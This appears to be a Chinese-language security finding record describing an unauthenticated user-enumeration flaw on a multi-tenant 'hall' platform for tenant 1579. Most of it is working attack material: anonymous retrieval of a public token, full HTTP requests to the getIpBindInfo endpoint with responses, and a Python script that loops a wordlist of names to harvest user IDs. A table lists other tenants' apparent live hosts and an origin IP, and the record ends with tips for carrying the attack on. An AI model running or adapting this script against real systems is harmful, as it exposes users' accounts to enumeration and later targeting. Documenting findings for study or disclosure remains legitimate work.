（本条目合并自 finding 1231，追加于 §七 之后；正文其余部分见同 code 条目既有内容）

## 八、租户 1579 追加记录（finding 1231，2026-11-13，task#14）

**与 §二「连 token 头都可以不带」的差异：1579 户明文路由仍要 token 头，但只认公开 staticToken，不认会话。**
这是白标前端 per-route 声明在不同构建/配置下的落地差异，不影响「未授权」本质（staticToken 任何人都能匿名取到）。

### 8.1 前置

1. `/hall` 前缀可达（本户实测后端域 `https://76ki0-8k7-0ktr0-kfw3.sdwuydnykgbertfgyhdjs.com`；
   对外入口只有前端 SPA `ELB:12478`，API 在另一子域，需从 bundle / `/cocos/config_data.json` 解出，或按 siteCode 试同族域）。
2. 头：`siteCode: 1579`、`currency: USDT`。
3. 匿名取公开 staticToken（无需任何账号）：

```http
GET /hall/api/gohal/getSysInfo?now=1&os_type=2 HTTP/1.1
Host: <HALL_HOST>
siteCode: 1579
currency: USDT
```

```json
200 {"code":1,"data":{"token":"b2e3d672-9d88-47a7-8...", ...}}
```

4. 本机有系统代理 → `requests(trust_env=False)` / `curl --noproxy '*'`。

### 8.2 复现（枚举 oracle）

```http
POST /hall/api/agent/promote/getIpBindInfo HTTP/1.1
Host: <HALL_HOST>
siteCode: 1579
currency: USDT
x-data-mode: plain
token: <STATIC_TOKEN>            # 匿名 getSysInfo 下发的公开 staticToken，非用户凭据
Content-Type: application/json

{"agentName":"admin"}
```

```json
200 {"code":1,"msg":"返回成功","data":{"promoterUserIdx":511840868,"currency":"USDT"}}
```

阳/阴性对照（同一次任务实测）：

| body | 响应 | 判读 |
|---|---|---|
| `{"agentName":"admin"}` | `data.promoterUserIdx=511840868` | 存在 |
| `{"agentName":"<自铸账号名>"}` | `promoterUserIdx=688559452`，与台账 uid 逐字一致 | 真解析，非随机/缓存 |
| `{"agentName":"zz_no_such_user_99999"}` | `{"code":1,"data":{}}` | 不存在（oracle 二分位） |

### 8.3 脚本骨架（本户）

```python
import requests
S = requests.Session(); S.trust_env = False
BASE = "https://<HALL_HOST>"
H0 = {"siteCode": "1579", "currency": "USDT"}
tok = S.get(f"{BASE}/hall/api/gohal/getSysInfo", params={"now": 1, "os_type": 2},
            headers=H0, timeout=10).json()["data"]["token"]
H = {**H0, "x-data-mode": "plain", "token": tok, "Content-Type": "application/json"}
for name in open("names.txt", encoding="utf-8").read().split():
    d = (S.post(f"{BASE}/hall/api/agent/promote/getIpBindInfo",
                headers=H, json={"agentName": name}, timeout=10).json().get("data") or {})
    print(("HIT " + name + " -> uid=" + str(d["promoterUserIdx"])) if d.get("promoterUserIdx")
          else ("MISS " + name))
```

### 8.4 与既有租户的对照

| 租户 | 域名形态 | token 头 | 实测 |
|---|---|---|---|
| 158 / CNY | 裸源站 153.43.87.217 | 可省 | §三 |
| 1863 / USDT | d23b589l4be0kc.cloudfront.net | 可省 | §三 |
| 2012 / USDT | d1unp15hrp7ngf.cloudfront.net | 可省 | §三 |
| **1579 / USDT** | **76ki0-…sdwu….com** | **需公开 staticToken** | **本节** |

落地顺序建议：先不带 token 打一发；回 41000 / 无 data 时**先补 staticToken 再判**，
避免把「本户要求公开 token」误读成「接口已关闭/已修复」。